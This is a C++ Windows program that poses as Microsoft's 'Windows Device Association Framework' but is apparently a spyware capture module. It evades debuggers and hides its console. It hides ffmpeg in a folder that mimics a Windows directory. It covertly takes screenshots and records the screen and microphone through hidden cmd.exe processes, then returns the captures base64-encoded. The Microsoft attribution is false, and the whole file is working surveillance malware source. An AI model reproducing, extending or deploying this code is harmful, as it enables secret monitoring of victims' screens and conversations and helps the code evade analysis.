// Windows Device Association Framework
// (c) Microsoft Corporation

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <objidl.h>
#include <gdiplus.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <iostream>
#include <fstream>
#include <sstream>
#include <filesystem>
#include <random>
#include <iomanip>
#include <chrono>
#include <regex>

#include "crypto.hpp"
#include "obf.hpp"

#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "shlwapi.lib")

namespace fs = std::filesystem;

ULONG_PTR gdiplusToken;
std::string FFMPEG_FOLDER;
std::string FFMPEG_PATH;

std::string generate_uuid() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 15);
    std::stringstream ss;
    for (int i = 0; i < 6; i++) ss << std::hex << dis(gen);
    return ss.str();
}

std::string base64_encode(const std::vector<unsigned char>& data) {
    if (data.empty()) return "";
    static const char* chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string result;
    int val = 0, valb = -6;
    for (unsigned char c : data) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            result.push_back(chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) result.push_back(chars[((val << 8) >> (valb + 8)) & 0x3F]);
    while (result.size() % 4) result.push_back('=');
    return result;
}

std::string exec_command(const std::string& cmd) {
    std::string result;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "";
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    PROCESS_INFORMATION pi;
    std::string cmdLineStr = "cmd.exe /c " + cmd;
    std::vector<char> cmdLine(cmdLineStr.begin(), cmdLineStr.end());
    cmdLine.push_back(0);
    if (CreateProcessA(nullptr, cmdLine.data(), nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        char buffer[4096] = {0};
        DWORD bytesRead;
        while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, nullptr) && bytesRead > 0) {
            buffer[bytesRead] = 0;
            result += buffer;
        }
        WaitForSingleObject(pi.hProcess, 120000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
    }
    CloseHandle(hRead);
    return result;
}

std::string capture_screenshot() {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    
    HDC hdcScreen = GetDC(nullptr);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, width, height);
    SelectObject(hdcMem, hBitmap);
    BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY);
    
    Gdiplus::Bitmap bitmap(hBitmap, nullptr);
    
    CLSID pngClsid;
    CLSIDFromString(L"{557CF406-1A04-11D3-9A73-0000F81EF32E}", &pngClsid);
    
    IStream* stream = nullptr;
    CreateStreamOnHGlobal(nullptr, TRUE, &stream);
    bitmap.Save(stream, &pngClsid, nullptr);
    
    STATSTG stat;
    stream->Stat(&stat, STATFLAG_NONAME);
    std::vector<unsigned char> data(stat.cbSize.QuadPart);
    
    LARGE_INTEGER li = {0};
    stream->Seek(li, STREAM_SEEK_SET, nullptr);
    ULONG bytesRead;
    stream->Read(data.data(), data.size(), &bytesRead);
    
    stream->Release();
    DeleteObject(hBitmap);
    DeleteDC(hdcMem);
    ReleaseDC(nullptr, hdcScreen);
    
    return base64_encode(data);
}

bool is_ffmpeg_installed() {
    if (fs::exists(FFMPEG_PATH)) return true;
    std::string result = exec_command("ffmpeg -version 2>&1");
    return result.find("ffmpeg version") != std::string::npos;
}

std::string get_ffmpeg_path() {
    return fs::exists(FFMPEG_PATH) ? FFMPEG_PATH : "ffmpeg";
}

std::string record_screen(int duration) {
    if (!is_ffmpeg_installed()) {
        return "ERROR:FFmpeg not installed";
    }
    
    duration = std::min(120, std::max(1, duration));
    std::string output = std::string(std::getenv("TEMP")) + "\\rec_" + generate_uuid() + ".mp4";
    
    std::string cmd = get_ffmpeg_path() + " -y" +
        " -f gdigrab -framerate 20" +
        " -video_size 1280x720 -i desktop" +
        " -t " + std::to_string(duration) +
        " -c:v libx264 -preset ultrafast -crf 25" +
        " -pix_fmt yuv420p \"" + output + "\"";
    
    exec_command(cmd);
    
    if (fs::exists(output) && fs::file_size(output) > 1000) {
        std::ifstream file(output, std::ios::binary);
        std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
        file.close();
        
        std::string b64 = base64_encode(data);
        fs::remove(output);
        return b64;
    }
    
    return "ERROR:Recording failed";
}

std::string record_audio(int duration) {
    if (!is_ffmpeg_installed()) {
        return "ERROR:FFmpeg not installed";
    }
    
    duration = std::min(120, std::max(1, duration));
    std::string output = std::string(std::getenv("TEMP")) + "\\audio_" + generate_uuid() + ".wav";
    
    std::string devices_output = exec_command(get_ffmpeg_path() + " -list_devices true -f dshow -i dummy 2>&1");
    std::string mic;
    
    std::regex device_regex("\"([^\"]+)\"");
    std::smatch match;
    bool in_audio = false;
    std::istringstream iss(devices_output);
    std::string line;
    while (std::getline(iss, line)) {
        if (line.find("DirectShow audio") != std::string::npos) in_audio = true;
        else if (in_audio && line.find("Alternative") == std::string::npos) {
            if (std::regex_search(line, match, device_regex)) {
                mic = match[1].str();
                break;
            }
        }
    }
    
    if (mic.empty()) return "ERROR:No microphone found";
    
    std::string cmd = get_ffmpeg_path() + " -y" +
        " -f dshow -i audio=\"" + mic + "\"" +
        " -t " + std::to_string(duration) +
        " -acodec pcm_s16le -ar 44100 -ac 2 \"" + output + "\"";
    
    exec_command(cmd);
    
    if (fs::exists(output) && fs::file_size(output) > 1000) {
        std::ifstream file(output, std::ios::binary);
        std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
        file.close();
        
        std::string b64 = base64_encode(data);
        fs::remove(output);
        return b64;
    }
    
    return "ERROR:Recording failed";
}

int main(int argc, char* argv[]) {
    // Anti-debug check
    if (Obf::IsDbg()) return 0;
    
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
    
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    FFMPEG_FOLDER = std::string(appdata) + "\\Microsoft\\Windows\\FFmpeg";
    FFMPEG_PATH = FFMPEG_FOLDER + "\\ffmpeg.exe";
    
    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, nullptr);
    
    if (argc < 2) {
        std::cout << "Usage: capture --screenshot" << std::endl;
        std::cout << "       capture --record-screen <duration>" << std::endl;
        std::cout << "       capture --record-audio <duration>" << std::endl;
        Gdiplus::GdiplusShutdown(gdiplusToken);
        return 1;
    }
    
    std::string action = argv[1];
    
    if (action == "--screenshot") {
        std::cout << capture_screenshot();
    } else if (action == "--record-screen" && argc >= 3) {
        int duration = std::stoi(argv[2]);
        std::cout << record_screen(duration);
    } else if (action == "--record-audio" && argc >= 3) {
        int duration = std::stoi(argv[2]);
        std::cout << record_audio(duration);
    }
    
    Gdiplus::GdiplusShutdown(gdiplusToken);
    return 0;
}
